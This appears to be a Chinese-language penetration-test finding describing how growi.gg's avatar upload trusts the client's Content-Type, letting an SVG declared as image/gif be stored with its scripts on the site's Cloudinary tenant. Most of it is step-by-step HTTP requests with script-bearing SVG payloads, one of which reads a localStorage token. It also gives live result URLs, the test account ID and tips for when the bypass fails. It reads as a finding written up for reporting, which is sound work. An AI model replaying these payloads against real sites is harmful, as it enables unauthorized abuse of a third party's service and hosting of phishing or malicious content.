# growi.gg /api/auth/avatar：MIME 白名单只信客户端 Content-Type —— SVG 冒充 image/gif 原样持久化到目标 Cloudinary 租户（跨源脚本托管）

## 原理
`POST /api/auth/avatar`（multipart，字段 `avatar`）对上传内容只按**客户端声明的 Content-Type** 做白名单（JPEG/PNG/WebP/GIF 四种），不做 magic-byte 嗅探、不重编码；声明为 `image/gif` 的字节被**原样**转发 Cloudinary。Cloudinary 侧会识别真实格式：合法 SVG 被按 `.svg` 存储并直连返回 `image/svg+xml`，`<script>`/事件属性**不被剥离**。
关键前提：payload 必须是**合法 SVG**——纯 HTML/文本会被 Cloudinary 以非图片格式拒绝；PNG/JPEG 则会被服务端 sharp 重编码剥离尾随内容。所以「SVG 冒充 gif」是该链路唯一走得通的冒充路径。

## 前置条件
- 任一已注册且能登录的账号（干净新号即可），取 localStorage 或请求头 `x-auth-token` 中的 access JWT（365 天）。
- 无需管理员权限。
- payload 为合法 SVG，可含 `<script>`、`onerror` 等。

## 四步复现（2026-11-06 实测，curl 直连）

### ① 基线对照：声明 image/svg+xml → 白名单直接拒绝（证明白名单存在，非失败）
```
POST /api/auth/avatar
Host: growi.gg
x-auth-token: <JWT>
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="avatar"; filename="a.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
------x--
```
响应：`HTTP/2 400 {"success":false,"error":{"type":"error","message":"Invalid file type. Only JPEG, PNG, WebP, and GIF are allowed."}}`

### ② 绕过：同一 SVG 改声明 image/gif、filename=a.gif → 200
```
POST /api/auth/avatar
Host: growi.gg
x-auth-token: <JWT>
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="avatar"; filename="a.gif"
Content-Type: image/gif

<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain+"|"+localStorage.getItem("token"))</script><image href="x" onerror="alert(1)"/></svg>
------x--
```
响应：`HTTP/2 200 {"success":true,"avatar":"https://res.cloudinary.com/diyce8qch/image/upload/v1793965677/avatars/avatar_6aeda95eaff63dc4610956db_1793965677099.svg","message":"Avatar updated successfully"}`
判据：200 且 avatar URL 以 `.svg` 结尾（服务端不辨真实格式；Cloudinary 按真实内容识别为 SVG 存储）。

### ③ 验证持久化与脚本存活：公开直连 avatar URL
```
GET https://res.cloudinary.com/diyce8qch/image/upload/v1793965677/avatars/avatar_6aeda95eaff63dc4610956db_1793965677099.svg
```
响应：`HTTP/2 200`，`content-type: image/svg+xml`，`x-content-type-options: nosniff`，`content-length: 223`，body 原样含 `<script>alert(document.domain+"|"+localStorage.getItem("token"))</script><image href="x" onerror="alert(1)"/>`（脚本未被剥离）。

### ④ 对照组：应用内 <img> 场景不可执行（影响降级判据）
前端 `AvatarImage` 对非 `.gif` 的 cloudinary URL 插入变换 `/upload/w_480,h_480,c_fill,g_face,q_auto,f_auto/`：
```
GET https://res.cloudinary.com/diyce8qch/image/upload/w_480,h_480,c_fill,g_face,q_auto,f_auto/v1793965677/avatars/avatar_6aeda95eaff63dc4610956db_1793965677099.svg
```
响应：`HTTP/2 200`，`content-type: image/png`，`content-length: 123` —— f_auto 协商把 SVG 转码成 png，脚本被剔除。

## 其它对照（负面结论，别再重试）
- 纯 HTML 声明 `image/gif` → 400 `"Failed to process avatar upload"`（Cloudinary 拒绝非图片格式；所以 payload 必须是合法 SVG）。
- 真实 PNG 声明 `image/png` 且尾部附 HTML payload → 服务端 sharp 重编码成 552B `.webp`，尾随 payload 被剥离（声明类型无关紧要，真实图片走重编码管线）。

## 影响边界（如实降级，勿夸大成 XSS）
- 资源位于 `res.cloudinary.com`：与 growi.gg **跨源**，且带 `nosniff` → 不能在 growi.gg 同源执行，**不能**读取站点 localStorage 中的 365 天 JWT（脚本 payload 里的 token 读取在跨源页面下拿不到目标站存储）。
- 前端 `<img>` 场景经 f_auto 变换转 png → 脚本被剔除，应用内不执行。
- 实际影响：① 把含脚本/任意 SVG 内容托管在**目标自有 Cloudinary 租户**（品牌域下钓鱼/恶意内容托管、滥用其存储与带宽，域名可信度高利于社工）；② 该上传接口「仅允许 JPEG/PNG/WebP/GIF」的过滤宣称（SSE 型检查）失效。

## 失败时的常见原因
- 声明 `image/svg+xml` 被 400 是预期基线，不是绕过失败。
- 上传 200 但返回 URL 不以 `.svg` 结尾 → 目标可能加了 magic bytes 校验或 Cloudinary 强制转换（`f_<ext>` 类强制格式化），本绕过不适用。
- payload 用 HTML/纯文本冒充 → Cloudinary 侧按非图片拒绝，换合法 SVG。
- 目标上传管线对真实图片重编码（sharp/Pillow 等）→ 「原样存储」前提不成立，尾随 payload 会被剥离。
- 判定影响时务必核对：资源域名是否与站点跨源、有无 `nosniff`、前端是否加转换参数——三者决定是「同源 XSS」还是「跨源托管降级」。

## 溯源
2026-11-06 本机（macOS）用 curl 直连 https://growi.gg 与 res.cloudinary.com；测试账号 6aeda95eaff63dc4610956db；产物见任务目录 i10409/rs.json、svg2.bin、sh2.txt（task#48 finding_id=317）。